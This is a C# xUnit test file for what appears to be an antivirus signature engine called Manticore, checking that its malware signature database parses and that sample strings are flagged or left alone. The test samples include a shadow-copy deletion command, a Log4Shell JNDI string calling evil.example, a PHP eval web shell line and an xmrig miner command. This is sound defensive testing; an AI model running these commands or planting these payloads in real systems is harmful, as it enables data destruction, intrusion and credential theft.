using System.Runtime.CompilerServices;
using System.Text;
using Manticore.Core;
using Manticore.Core.Models;
using Manticore.Core.Signatures;
using Xunit;

namespace Manticore.Tests;

/// <summary>Guards the database that ships in data/signatures.json: every rule must parse and fire.</summary>
public sealed class SignatureCoverageTests : IDisposable
{
    private readonly string _dir = Path.Combine(Path.GetTempPath(), "manticore-sigs", Guid.NewGuid().ToString("N"));

    public SignatureCoverageTests() => Directory.CreateDirectory(_dir);

    public void Dispose()
    {
        try { Directory.Delete(_dir, true); } catch (IOException) { }
    }

    private static string DatabasePath([CallerFilePath] string origin = "") =>
        Path.GetFullPath(Path.Combine(Path.GetDirectoryName(origin)!, "..", "..", "data", "signatures.json"));

    private ManticoreEngine Engine() => new(SignatureDatabase.LoadFromFile(DatabasePath()));

    private FileScanResult Scan(ManticoreEngine engine, string name, string content)
    {
        var path = Path.Combine(_dir, name);
        File.WriteAllText(path, content, Encoding.ASCII);
        return engine.ScanFile(path);
    }

    [Fact]
    public void ShippedDatabase_ParsesEveryRule_AndCoversFamilies()
    {
        var db = SignatureDatabase.LoadFromFile(DatabasePath());
        Assert.Empty(db.LoadWarnings);
        Assert.True(db.Count >= 45, $"only {db.Count} signatures in the shipped database");
        Assert.True(db.Rules.Count >= 40, $"only {db.Rules.Count} rules parsed");
        foreach (var name in new[]
                 {
                     "Ransomware.WannaCry", "Ransomware.LockBit", "Ransomware.BlackCat.ALPHV",
                     "Ransomware.Conti", "Ransomware.REvil.Sodinokibi", "Ransomware.Ryuk",
                     "Behavior.Ransomware.ShadowCopyDeletion", "Wiper.NotPetya",
                     "Infostealer.RedLine", "RAT.njRAT", "RAT.Remcos", "Loader.CobaltStrike.Beacon",
                     "Botnet.Mirai", "Miner.XMRig", "Webshell.ChinaChopper", "Exploit.Log4Shell",
                     "Behavior.Credential.LsassDump", "Behavior.DefenseEvasion.AmsiBypass"
                 })
            Assert.Contains(db.Entries, e => e.Name == name);
    }

    [Fact]
    public void ShippedDatabase_DetectsKnownFamilies()
    {
        var engine = Engine();
        var samples = new (string File, string Content, string Threat)[]
        {
            ("wcry.dat", "MZ WanaCrypt0r 2.0 payload tasksche.exe drops file.WNCRY", "Ransomware.WannaCry"),
            ("lockbit.dat", "LockBit 3.0 affiliate build Restore-My-Files.txt ext .lockbit", "Ransomware.LockBit"),
            ("conti.dat", "CONTI encryptor v3 marker .conti mutex", "Ransomware.Conti"),
            ("shadow.bat", "vssadmin delete shadows /all /quiet\nwbadmin delete catalog -quiet", "Behavior.Ransomware.ShadowCopyDeletion"),
            ("miner.dat", "xmrig --url stratum+tcp://pool.example:3333 --donate-level 1", "Miner.XMRig"),
            ("redline.dat", "cfg namespace RedLine Stealer grabber", "Infostealer.RedLine"),
            ("log4shell.dat", "GET /?x=${jndi:ldap://evil.example/a} HTTP/1.1", "Exploit.Log4Shell"),
            ("shell.php", "<?php @eval($_POST['cmd']); ?>", "Webshell.ChinaChopper"),
            ("lsass.dat", "MiniDumpWriteDump dbghelp.dll dump of lsass.exe memory", "Behavior.Credential.LsassDump"),
            ("beacon.dat", "\\\\.\\pipe\\msagent_123 server profile MSSE-4.9", "Loader.CobaltStrike.Beacon")
        };

        foreach (var (file, content, expected) in samples)
        {
            var result = Scan(engine, file, content);
            Assert.True(result.IsThreat, $"{file} was not detected");
            Assert.Equal(expected, result.Threat!.ThreatName);
        }
    }

    [Fact]
    public void ShippedDatabase_LeavesBusinessDocumentsAlone()
    {
        var engine = Engine();
        var benign = new (string File, string Content)[]
        {
            ("report.txt", "The quarterly report lists revenue by region. See the shared drive for details."),
            ("cars.txt", "Redline sports car review: 0-60 in 3.9 seconds, tested on a closed track."),
            ("notes.md", "Release notes: fixed the installer and improved the dashboard layout."),
            ("invoice.txt", "Invoice 4021 is due on 30 March. Total 1,240 USD, paid by card.")
        };

        foreach (var (file, content) in benign)
        {
            var result = Scan(engine, file, content);
            Assert.False(result.IsThreat, $"{file} was flagged as {result.Threat?.ThreatName}");
        }
    }
}
